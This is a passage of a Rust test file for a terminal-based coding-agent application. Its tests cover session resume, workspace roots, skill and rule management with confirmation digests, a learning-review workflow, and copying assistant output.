    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_session = Some(current);
    let config = CaConfig::default();
    let config_store = ConfigStore::new(temp.path().join("config.toml"));

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Resume,
            args: String::new(),
        },
        &session_store,
        &config,
        &config_store,
    );

    assert!(!state.session_picker_open);
    assert_eq!(
        state.status_message.as_deref(),
        Some("No previous sessions")
    );
}

#[test]
fn sessions_browser_opens_for_archives_when_current_is_the_only_active_session() {
    let temp = tempfile::tempdir().unwrap();
    let session_store = session::SessionStore::with_archive(
        temp.path().join("sessions"),
        temp.path().join("archive"),
    );
    let mut current =
        session::SessionV2::new("Current", "/workspace", "local", "coder", Vec::new());
    session_store.save(&mut current).unwrap();
    let mut archived =
        session::SessionV2::new("Archived", "/workspace", "local", "coder", Vec::new());
    session_store.save(&mut archived).unwrap();
    session_store
        .archive(&archived.id.to_string(), archived.id)
        .unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_session = Some(current);
    let config = CaConfig::default();
    let config_store = ConfigStore::new(temp.path().join("config.toml"));

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Resume,
            args: String::new(),
        },
        &session_store,
        &config,
        &config_store,
    );

    assert!(state.session_picker_open);
    assert_eq!(state.session_archive_list.len(), 1);
}

#[test]
fn bare_ui_keeps_selection_process_only_and_guides_persistent_commands() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    let original = toml::to_string_pretty(&CaConfig::default_config()).unwrap();
    std::fs::write(&config_path, &original).unwrap();
    let store = ConfigStore::for_profile(&config_path, runtime::ActiveProfile::Bare);
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut config = store.load_with_env(|_| None).unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);
    let selected = ModelInfo {
        provider: "deepseek".into(),
        id: "deepseek-v4-pro".into(),
        display_name: "deepseek-v4-pro".into(),
    };

    execute_input_action(
        &mut state,
        tui::commands::InputAction::SelectModel(selected.clone()),
        &sessions,
        &mut config,
        &store,
    );
    assert_eq!(state.current_model, Some(selected));
    assert_eq!(config.defaults.provider, "deepseek");
    assert_eq!(std::fs::read_to_string(&config_path).unwrap(), original);
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("bare run"));

    for command in [
        tui::commands::CommandId::Save,
        tui::commands::CommandId::Resume,
        tui::commands::CommandId::Skills,
        tui::commands::CommandId::Mcp,
    ] {
        execute_command_action(
            &mut state,
            tui::commands::CommandAction {
                id: command,
                args: String::new(),
            },
            &sessions,
            &config,
            &store,
        );
        assert!(state
            .status_message
            .as_deref()
            .unwrap()
            .contains("bare profile"));
    }
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Provider,
            args: "setup".into(),
        },
        &sessions,
        &config,
        &store,
    );
    assert!(state.provider_manager.is_some());
}

#[test]
fn restoring_missing_workspace_roots_warns_without_granting_them() {
    let current = tempfile::tempdir().unwrap();
    let missing = current.path().join("missing-primary");
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(current.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    let original_root = state.workspace.primary().unwrap().path.clone();
    let mut session = session::SessionV2::new(
        "missing",
        missing.to_string_lossy(),
        "local",
        "coder",
        Vec::new(),
    );
    session.workspace_roots = vec![current.path().join("also-missing").display().to_string()];

    apply_loaded_session(&mut state, session);

    assert_eq!(state.workspace.primary().unwrap().path, original_root);
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("missing workspace roots"));
}

#[test]
fn restoring_changed_skill_reference_requires_reconfirmation() {
    let temp = tempfile::tempdir().unwrap();
    let skill_dir = temp.path().join(".ca/skills/deploy");
    std::fs::create_dir_all(&skill_dir).unwrap();
    let skill_path = skill_dir.join("SKILL.md");
    std::fs::write(
        &skill_path,
        "---\nname: deploy\ndescription: Deploy\n---\ncurrent body",
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    state.skills = std::sync::Arc::new(std::sync::Mutex::new(skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(temp.path().join(".ca/skills")),
            project_boundary: Some(temp.path().to_path_buf()),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    )));
    let mut session = session::SessionV2::new(
        "changed skill",
        temp.path().to_string_lossy(),
        "local",
        "coder",
        Vec::new(),
    );
    session.active_skills = vec![skills::ActiveSkillRef {
        id: "deploy".into(),
        path: std::fs::canonicalize(skill_path).unwrap(),
        sha256: "stale-hash".into(),
    }];

    apply_loaded_session(&mut state, session);

    assert!(!state.skills.lock().unwrap().is_active("deploy"));
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("requires reconfirmation"));
}

#[test]
fn restoring_session_rediscovers_skills_under_the_restored_primary_root() {
    let launch = tempfile::tempdir().unwrap();
    let restored = tempfile::tempdir().unwrap();
    let skill_dir = restored.path().join(".ca/skills/deploy");
    std::fs::create_dir_all(&skill_dir).unwrap();
    std::fs::write(
        skill_dir.join("SKILL.md"),
        "---\nname: deploy\ndescription: Deploy\n---\nrestored body",
    )
    .unwrap();
    let mut restored_registry = skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(restored.path().join(".ca/skills")),
            project_boundary: Some(restored.path().to_path_buf()),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    );
    restored_registry.activate_exact("deploy").unwrap();
    let references = restored_registry.active_refs();

    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(launch.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    state.skills = std::sync::Arc::new(std::sync::Mutex::new(skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(launch.path().join(".ca/skills")),
            project_boundary: Some(launch.path().to_path_buf()),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    )));
    let mut session = session::SessionV2::new(
        "restored skills",
        restored.path().to_string_lossy(),
        "local",
        "coder",
        Vec::new(),
    );
    session.active_skills = references;

    apply_loaded_session(&mut state, session);

    assert!(state.skills.lock().unwrap().is_active("deploy"));
    assert_eq!(
        state.workspace.primary().unwrap().path,
        std::fs::canonicalize(restored.path()).unwrap()
    );
}

#[test]
fn add_dir_confirmation_and_workspace_management_are_session_scoped() {
    let primary = tempfile::tempdir().unwrap();
    let additional = tempfile::tempdir().unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(primary.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();

    begin_add_directory(&mut state, additional.path().to_str().unwrap());
    assert_eq!(state.workspace.roots().len(), 1);
    let interaction_id = state.interaction.as_ref().unwrap().id;
    resolve_workspace_root_confirmation(
        &mut state,
        crate::interaction::InteractionResolution {
            id: interaction_id,
            tool_call_id: None,
            outcome: crate::interaction::InteractionOutcome::Answer(
                crate::interaction::InteractionAnswer {
                    selected: vec!["yes".into()],
                    text: None,
                },
            ),
        },
    );
    assert_eq!(state.workspace.roots().len(), 2);
    let additional_root = state
        .workspace
        .roots()
        .iter()
        .find(|root| !root.primary)
        .unwrap()
        .clone();

    manage_workspace_command(
        &mut state,
        &format!("cd {}", additional_root.path.display()),
    );
    assert_eq!(state.workspace.cwd(), additional_root.path);
    manage_workspace_command(&mut state, &format!("remove {}", additional_root.id));
    assert_eq!(state.workspace.roots().len(), 1);
    assert_eq!(
        state.workspace.cwd(),
        state.workspace.primary().unwrap().path
    );
}

#[test]
fn named_workspace_commands_round_trip_without_touching_session_storage() {
    let temp = tempfile::tempdir().unwrap();
    let primary = temp.path().join("primary");
    let additional = temp.path().join("additional");
    let other = temp.path().join("other");
    std::fs::create_dir_all(&primary).unwrap();
    std::fs::create_dir_all(&additional).unwrap();
    std::fs::create_dir_all(&other).unwrap();
    let primary = std::fs::canonicalize(primary).unwrap();
    let additional = std::fs::canonicalize(additional).unwrap();
    let other = std::fs::canonicalize(other).unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.active_profile = runtime::ActiveProfile::Named("test".into());
    state.workspace =
        workspace::WorkspaceContext::from_roots(&primary, std::slice::from_ref(&additional))
            .unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    state.workspace_catalog = Some(workspace_catalog::WorkspaceCatalogStore::new(
        temp.path().join("profile/workspaces/catalog-v1.json"),
    ));

    manage_workspace_command(&mut state, "save demo");
    assert_eq!(
        state.status_message.as_deref(),
        Some("Saved workspace demo")
    );
    state.workspace = workspace::WorkspaceContext::from_primary(other.clone(), other);
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    manage_workspace_command(&mut state, "load demo");
    assert_eq!(state.workspace.primary().unwrap().path, primary);
    assert_eq!(state.workspace.roots()[1].path, additional);
    manage_workspace_command(&mut state, "list");
    assert!(state.pager_open);
    assert!(state.pager_content.contains("demo  2 root(s)"));
    manage_workspace_command(&mut state, "delete demo");
    assert_eq!(
        state.status_message.as_deref(),
        Some("Deleted workspace demo")
    );
    assert!(state
        .workspace_catalog
        .as_ref()
        .unwrap()
        .list()
        .unwrap()
        .is_empty());
}

#[test]
fn bare_profile_rejects_named_workspace_commands_but_not_process_roots() {
    let root = tempfile::tempdir().unwrap();
    let additional = tempfile::tempdir().unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.active_profile = runtime::ActiveProfile::Bare;
    state.workspace = workspace::WorkspaceContext::discover(root.path()).unwrap();
    assert!(state.workspace.add_root(additional.path(), false).is_ok());
    manage_workspace_command(&mut state, "save demo");
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("unavailable in the bare profile"));
}

#[test]
fn rule_manager_previews_confirms_persists_and_rejects_editor_drift() {
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().join("home");
    let project = temp.path().join("project");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(&project).unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.run_capabilities =
        runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Default);
    state.rules_home = Some(std::fs::canonicalize(&home).unwrap());
    state.workspace = workspace::WorkspaceContext::discover(&project).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    refresh_rules(&mut state);
    let sessions = session::SessionStore::new(temp.path().join("sessions"));

    manage_rule_command(
        &mut state,
        "create project rust manual Rust conventions :: Use rustfmt.",
        &sessions,
    );
    let create_digest = state
        .asset_mutation_preview
        .as_ref()
        .unwrap()
        .confirmation_digest
        .clone();
    assert!(state.pager_content.contains("rule create preview"));
    manage_rule_command(&mut state, &format!("confirm {create_digest}"), &sessions);
    let id = "workspace-0/rust";
    assert!(state.rules.find(id).is_some());

    manage_rule_command(&mut state, &format!("activate {id}"), &sessions);
    assert!(state.manual_rule_ids.contains(id));
    let saved = sessions
        .load(&state.current_session.as_ref().unwrap().id.to_string())
        .unwrap();
    assert_eq!(saved.manual_rule_ids, [id]);

    manage_rule_command(
        &mut state,
        &format!("edit {id} manual Revised conventions :: Use cargo fmt."),
        &sessions,
    );
    let edit = state.asset_mutation_preview.clone().unwrap();
    std::fs::write(&edit.target, "external drift").unwrap();
    manage_rule_command(
        &mut state,
        &format!("confirm {}", edit.confirmation_digest),
        &sessions,
    );
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("changed after preview"));
    assert_eq!(
        std::fs::read_to_string(&edit.target).unwrap(),
        "external drift"
    );

    manage_rule_command(&mut state, "reload", &sessions);
    manage_rule_command(&mut state, &format!("delete {id}"), &sessions);
    let delete_digest = state
        .asset_mutation_preview
        .as_ref()
        .unwrap()
        .confirmation_digest
        .clone();
    manage_rule_command(&mut state, &format!("confirm {delete_digest}"), &sessions);
    assert!(!edit.target.exists());
    assert!(!state.manual_rule_ids.contains(id));
}

#[test]
fn command_manager_keeps_builtins_and_foreign_commands_read_only() {
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().join("home");
    let project = temp.path().join("project");
    std::fs::create_dir_all(home.join(".claude/commands")).unwrap();
    std::fs::create_dir_all(&project).unwrap();
    std::fs::write(
        home.join(".claude/commands/foreign.md"),
        "---\ndescription: Foreign command\n---\n\nRead only body\n",
    )
    .unwrap();
    let paths = runtime::RuntimePaths::from_home(home.clone());
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.run_capabilities =
        runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Default);
    state.active_profile = runtime::ActiveProfile::Default;
    state.rules_home = Some(std::fs::canonicalize(&home).unwrap());
    state.workspace = workspace::WorkspaceContext::discover(&project).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    state.prompt_commands = prompt_commands::PromptCommandRegistry::discover_for_workspace(
        &paths,
        &state.active_profile,
        &state.workspace,
    );

    manage_prompt_command(
        &mut state,
        "create project inspect-local Review changes :: Inspect the current diff.",
    );
    let create_digest = state
        .asset_mutation_preview
        .as_ref()
        .unwrap()
        .confirmation_digest
        .clone();
    manage_prompt_command(&mut state, &format!("confirm {create_digest}"));
    assert!(state.prompt_commands.find("inspect-local").is_some());

    manage_prompt_command(
        &mut state,
        "create project help Replace builtin :: This must fail.",
    );
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("built-in"));

    state.prompt_commands = prompt_commands::PromptCommandRegistry::discover_for_workspace(
        &paths,
        &state.active_profile,
        &state.workspace,
    );
    manage_prompt_command(&mut state, "delete foreign");
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("read-only"));

    manage_prompt_command(&mut state, "edit inspect-local Revised :: New body");
    let edit = state.asset_mutation_preview.clone().unwrap();
    std::fs::write(&edit.target, "external drift").unwrap();
    manage_prompt_command(&mut state, &format!("confirm {}", edit.confirmation_digest));
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("changed after preview"));
    assert_eq!(
        std::fs::read_to_string(edit.target).unwrap(),
        "external drift"
    );
}

#[test]
fn conditional_rules_enter_system_prompt_only_for_host_selected_paths() {
    let temp = tempfile::tempdir().unwrap();
    let project = temp.path().join("project");
    std::fs::create_dir_all(project.join(".ca/rules")).unwrap();
    std::fs::create_dir_all(project.join("src")).unwrap();
    std::fs::write(project.join("src/lib.rs"), "pub fn example() {}\n").unwrap();
    std::fs::write(
            project.join(".ca/rules/rust.md"),
            "---\ndescription: Rust rule\nactivation: glob\nglobs: [\"src/*.rs\"]\n---\nOnly for explicit Rust files.",
        )
        .unwrap();
    let workspace = workspace::WorkspaceContext::discover(&project).unwrap();
    let registry = rules::RuleRegistry::discover_workspace_only(&workspace);
    let manual = std::collections::BTreeSet::new();
    let prose_only = registry.render_active(&manual, &[], &workspace);
    assert!(
        prose_only.is_empty(),
        "ordinary prose path names must not activate globs"
    );
    let explicit = attachments::explicit_file_paths("@src/lib.rs", &workspace, &[]).unwrap();
    let active = registry.render_active(&manual, &explicit, &workspace);
    let prompt = build_system_prompt_parts_with_memory_workspace_and_rules(
        workspace.cwd().to_str().unwrap(),
        Some(&workspace),
        false,
        None,
        "",
        Some(&active),
    )
    .render();
    assert!(prompt.contains("Only for explicit Rust files."));
}

#[test]
fn legacy_learning_pages_start_the_direct_run_without_a_modal() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learning_review_view = Some(codex_learning::TuiLearningView {
        kind: codex_learning::TuiLearningViewKind::Evidence,
        content: "evidence".into(),
        evidence: Some(codex_learning::TuiEvidenceBinding {
            digest: "a".repeat(64),
            messages: 12,
            planned_calls: 3,
            route: "test/model".into(),
            estimated_cost: "USD 0.25 maximum".into(),
        }),
        proposal: None,
    });

    open_learning_review_actions(&mut state);
    assert!(state.interaction.is_none());
    assert_eq!(
        state.learning_review_request,
        Some(codex_learning::TuiLearningRequest::Direct {
            focus: String::new(),
            allow_memory: true,
            migration_notice: true,
        })
    );
    assert!(!state.pager_open);
    assert!(!state.learning_review_pager_open);
}

#[test]
fn proposal_confirmation_applies_on_yes_and_leaves_the_proposal_pending_on_no() {
    let proposal_view = || codex_learning::TuiLearningView {
        kind: codex_learning::TuiLearningViewKind::Proposal,
        content: "proposal ready\n\ny applies these changes. n leaves them pending.".into(),
        evidence: None,
        proposal: Some(codex_learning::TuiProposalBinding {
            digest: "c".repeat(64),
            memory_items: 2,
            skill_items: 0,
        }),
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learning_review_view = Some(proposal_view());
    state.pager_open = true;
    state.learning_review_pager_open = true;

    open_learning_review_actions(&mut state);
    assert!(state.learning_review_request.is_none());
    assert!(!state.learning_review_busy);
    assert!(state.learning_review_interaction);
    let interaction = state.interaction.as_ref().expect("proposal confirmation");
    assert_eq!(
        interaction.request.question,
        "Apply this learning proposal?"
    );
    assert!(interaction
        .request
        .description
        .as_deref()
        .unwrap()
        .contains("y applies them. n leaves them pending."));

    let resolution = state
        .interaction
        .as_mut()
        .unwrap()
        .handle_key(
            crossterm::event::KeyCode::Char('y'),
            crossterm::event::KeyModifiers::NONE,
        )
        .expect("y answers yes");
    state.interaction = None;
    assert!(resolve_learning_review_decision(&mut state, &resolution));
    assert_eq!(
        state.learning_review_request,
        Some(codex_learning::TuiLearningRequest::ApplyProposal {
            digest: "c".repeat(64),
            scope: codex_learning::TuiLearningApplyScope::All,
        })
    );
    assert!(state.learning_review_busy);

    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learning_review_view = Some(proposal_view());
    open_learning_proposal_confirmation(&mut state);
    let resolution = state
        .interaction
        .as_mut()
        .unwrap()
        .handle_key(
            crossterm::event::KeyCode::Char('n'),
            crossterm::event::KeyModifiers::NONE,
        )
        .expect("n answers no");
    state.interaction = None;
    assert!(resolve_learning_review_decision(&mut state, &resolution));
    assert!(state.learning_review_request.is_none());
    assert!(!state.learning_review_busy);
    assert_eq!(
        state.status_message.as_deref(),
        Some("Learning review left pending")
    );
    assert!(state.pager_open);

    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learning_review_view = Some(proposal_view());
    open_learning_proposal_confirmation(&mut state);
    let resolution = state
        .interaction
        .as_mut()
        .unwrap()
        .handle_key(
            crossterm::event::KeyCode::Esc,
            crossterm::event::KeyModifiers::NONE,
        )
        .expect("esc cancels");
    state.interaction = None;
    assert!(resolve_learning_review_decision(&mut state, &resolution));
    assert!(state.learning_review_request.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Learning review left pending")
    );
}

#[test]
fn learn_and_distill_commands_route_directly_with_legacy_aliases_and_controls() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# direct learning command test\n").unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.run_capabilities =
        runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Default);

    let cases = [
        (
            tui::commands::CommandId::Learn,
            "BSD transfer checks",
            codex_learning::TuiLearningRequest::Direct {
                focus: "BSD transfer checks".into(),
                allow_memory: true,
                migration_notice: false,
            },
        ),
        (
            tui::commands::CommandId::Learn,
            "review",
            codex_learning::TuiLearningRequest::Direct {
                focus: String::new(),
                allow_memory: true,
                migration_notice: true,
            },
        ),
        (
            tui::commands::CommandId::Learn,
            "approve",
            codex_learning::TuiLearningRequest::Direct {
                focus: String::new(),
                allow_memory: true,
                migration_notice: true,
            },
        ),
        (
            tui::commands::CommandId::Distill,
            "",
            codex_learning::TuiLearningRequest::Direct {
                focus: String::new(),
                allow_memory: false,
                migration_notice: false,
            },
        ),
        (
            tui::commands::CommandId::Distill,
            "run seedbox checks",
            codex_learning::TuiLearningRequest::Direct {
                focus: "seedbox checks".into(),
                allow_memory: false,
                migration_notice: false,
            },
        ),
    ];
    for (id, args, expected) in cases {
        state.learning_review_busy = false;
        execute_command_action(
            &mut state,
            tui::commands::CommandAction {
                id,
                args: args.into(),
            },
            &sessions,
            &config,
            &config_store,
        );
        assert_eq!(state.learning_review_request.take(), Some(expected));
        assert!(!state.pager_open);
        assert!(!state.learning_review_pager_open);
    }

    state.learning_review_busy = false;
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Learn,
            args: "status".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(
        state.learning_review_request.take(),
        Some(codex_learning::TuiLearningRequest::Status { run_id: None })
    );

    state.learning_review_busy = false;
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Distill,
            args: "off".into(),
        },
        &sessions,
        &config,
        &config_store,
    );
    assert_eq!(
        state.maintenance_request,
        Some(learning::MaintenanceRequest {
            kind: learning::MaintenanceKind::Distill,
            action: learning::MaintenanceCommandAction::SetEnabled(false),
        })
    );
}

#[test]
fn busy_learning_review_does_not_open_mutation_choices() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learning_review_generation = 7;
    assert!(learning_review_generation_is_current(&state, 7));
    assert!(!learning_review_generation_is_current(&state, 6));
    state.learning_review_busy = true;
    open_learning_review_actions(&mut state);
    assert!(state.interaction.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Learning is still running; Esc cancels it")
    );
}

#[test]
fn learning_review_completion_rejects_stale_results_and_respects_closed_pager() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learning_review_generation = 7;
    state.learning_review_busy = true;
    state.pager_content = "unrelated page".into();
    state.pager_open = false;
    state.learning_review_pager_open = false;
    let result = || {
        Ok(codex_learning::TuiLearningTaskResult {
            view: codex_learning::TuiLearningView {
                kind: codex_learning::TuiLearningViewKind::Proposal,
                content: "proposal ready".into(),
                evidence: None,
                proposal: Some(codex_learning::TuiProposalBinding {
                    digest: "c".repeat(64),
                    memory_items: 1,
                    skill_items: 0,
                }),
            },
            notice: "Proposal ready".into(),
            refreshed_after_drift: false,
        })
    };

    assert!(!apply_learning_review_task_result(&mut state, result(), 6));
    assert!(state.learning_review_busy);
    assert!(state.learning_review_view.is_none());
    assert!(apply_learning_review_task_result(&mut state, result(), 7));
    assert!(!state.learning_review_busy);
    assert!(state.pager_open);
    assert!(state.learning_review_pager_open);
    assert!(state.learning_review_interaction);
    assert!(state.learning_review_request.is_none());
    assert_eq!(
        state
            .interaction
            .as_ref()
            .map(|interaction| interaction.request.question.as_str()),
        Some("Apply this learning proposal?")
    );
    assert_eq!(state.pager_content, "proposal ready");
    assert_eq!(
        state.learning_review_view.as_ref().map(|view| view.kind),
        Some(codex_learning::TuiLearningViewKind::Proposal)
    );

    let mut evidence = AppState::new(crate::context::ShellHistory::in_memory());
    evidence.learning_review_generation = 7;
    evidence.learning_review_busy = true;
    assert!(apply_learning_review_task_result(
        &mut evidence,
        Ok(codex_learning::TuiLearningTaskResult {
            view: codex_learning::TuiLearningView {
                kind: codex_learning::TuiLearningViewKind::Evidence,
                content: "evidence ready".into(),
                evidence: None,
                proposal: None,
            },
            notice: "Evidence ready".into(),
            refreshed_after_drift: false,
        }),
        7,
    ));
    assert!(evidence.interaction.is_none());
    assert!(!evidence.learning_review_interaction);
    assert!(!evidence.learning_review_pager_open);
}

#[test]
fn direct_learning_receipt_replaces_inline_progress_without_opening_a_pager() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learning_review_generation = 4;
    state.learning_review_busy = true;
    assert!(apply_learning_review_progress(
        &mut state,
        codex_learning::TuiLearningProgress {
            completed_calls: 1,
            total_calls: 8,
            operation: "Searching repeated BSD checks".into(),
            model: Some("mimo/mimo-v2.5-pro".into()),
            activities: vec!["Search · “BSD rsync” · 6 matching sessions (collapsed)".into(),],
        },
        4,
    ));
    assert_eq!(state.messages.len(), 1);
    assert!(state.messages[0]
        .content
        .contains("Model: `mimo/mimo-v2.5-pro` · up to 8 turns"));
    assert!(state.messages[0].content.contains("## Investigation"));
    assert!(state.messages[0]
        .content
        .contains("Search · “BSD rsync” · 6 matching sessions (collapsed)"));
    let result = Ok(codex_learning::TuiLearningTaskResult {
            view: codex_learning::TuiLearningView {
                kind: codex_learning::TuiLearningViewKind::Receipt,
                content: "Inventory\n\nShortlist\n\nCreated or extended\n- /check-bsd\n\nSkipped\n- one-offs\n\nNeeds more evidence\n- dedup\n\nRun: abc · 2 adaptive turns".into(),
                evidence: None,
                proposal: None,
            },
            notice: "Learning completed and published".into(),
            refreshed_after_drift: false,
        });
    assert!(apply_learning_review_task_result(&mut state, result, 4));
    assert!(!state.pager_open);
    assert!(!state.learning_review_pager_open);
    assert_eq!(state.messages.len(), 1);
    assert!(state.messages[0].content.contains("Created or extended"));
    assert!(!state.messages[0].content.contains("Source revisions"));
}

#[test]
fn learning_progress_is_generation_tagged_and_survives_closed_pager() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learning_review_generation = 9;
    state.learning_review_busy = true;
    state.learning_review_pager_open = false;
    state.pager_open = false;
    let progress = codex_learning::TuiLearningProgress {
        completed_calls: 2,
        total_calls: 7,
        operation: "Distill 1/4".into(),
        model: Some("test/model".into()),
        activities: vec!["Inspect · 2 selected sessions (collapsed)".into()],
    };

    assert!(!apply_learning_review_progress(
        &mut state,
        progress.clone(),
        8
    ));
    assert!(state.learning_review_progress.is_none());
    assert!(apply_learning_review_progress(
        &mut state,
        progress.clone(),
        9
    ));
    assert!(!state.pager_open, "progress must not reopen a closed pager");
    assert_eq!(state.learning_review_progress, Some(progress.clone()));
    assert!(state.status_message.as_deref().unwrap().contains("2/7"));

    state.learning_review_pager_open = true;
    assert!(apply_learning_review_progress(&mut state, progress, 9));
    assert!(!state.pager_open);
    assert_eq!(state.messages.len(), 1);
    assert!(state.messages[0].content.contains("Distill 1/4"));
    state.learning_review_busy = false;
    assert!(!apply_learning_review_progress(
        &mut state,
        codex_learning::TuiLearningProgress {
            completed_calls: 3,
            total_calls: 7,
            operation: "stale".into(),
            model: None,
            activities: Vec::new(),
        },
        9,
    ));
}

#[test]
fn copy_last_skips_empty_tool_only_tail_and_prefers_active_stream() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "last complete answer".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: String::new(),
            tool_calls: Some(vec![ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "tool-tail".into(),
                name: "read_file".into(),
                arguments: r#"{"path":"visible.txt"}"#.into(),
                status: ToolStatus::Done,
                output: Some("visible tool output".into()),
                started_at: None,
            }]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    let copied = std::cell::RefCell::new(String::new());
    assert!(copy_last_assistant_response_with(&mut state, |text| {
        *copied.borrow_mut() = text.to_string();
        Ok(())
    }));
    assert_eq!(&*copied.borrow(), "last complete answer");

    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: "current streamed answer 界".into(),
        tool_calls: Vec::new(),
        thinking: None,
        response_items: Vec::new(),
        last_usage: None,
        usage_handle: crate::usage::UsageHandle::test_handle(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    assert!(copy_last_assistant_response_with(&mut state, |text| {
        *copied.borrow_mut() = text.to_string();
        Ok(())
    }));
    assert_eq!(&*copied.borrow(), "current streamed answer 界");
}

#[test]
fn completion_notifications_fail_closed_to_focused_when_focus_is_unknown() {
    assert!(!completion_notifications_enabled(
        ui_settings::NotificationStyle::Bel,
        true
    ));
    assert!(completion_notifications_enabled(
        ui_settings::NotificationStyle::Osc9,
        false
    ));
    assert!(!completion_notifications_enabled(
        ui_settings::NotificationStyle::Off,
        false
    ));
    assert!(AppState::default().terminal_focused);
}

#[test]
fn copy_picker_preserves_exact_visible_parts_without_exposing_opaque_provider_state() {
    let source = crate::agent::stream::ProviderStateSourceV1::for_test(
        "fixture",
        crate::agent::provider::ProviderProtocol::OpenAiResponses,
    );
    let message = Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "answer\nwith spacing".into(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-1".into(),
            name: "run_command".into(),
            arguments: "{\"cmd\":\"true\"}".into(),
            status: ToolStatus::Done,
            output: Some("done\nexactly".into()),
            started_at: None,
        }]),
        thinking: Some("visible thought".into()),
        timestamp: chrono::Utc::now(),
        response_items: vec![
            crate::agent::stream::ProviderResponseItem::ResponsesOutput {
                privacy_prefix_sha256: None,
                source,
                output_index: 0,
                item: serde_json::json!({
                    "type": "message",
                    "encrypted_content": "must-not-copy",
                    "content": [
                        {"type": "output_text", "text": "provider-visible"},
                        {"type": "reasoning", "text": "must-not-copy-either"}
                    ]
                }),
            },
        ],
    };
    let picker = copy_picker_message(&message).unwrap();
    let values = picker
        .parts
        .iter()
        .map(|part| part.value.as_str())
        .collect::<Vec<_>>();
    assert!(values.contains(&"answer\nwith spacing"));
    assert!(values.contains(&"{\"cmd\":\"true\"}"));
    assert!(values.contains(&"done\nexactly"));
    assert!(values.contains(&"visible thought"));
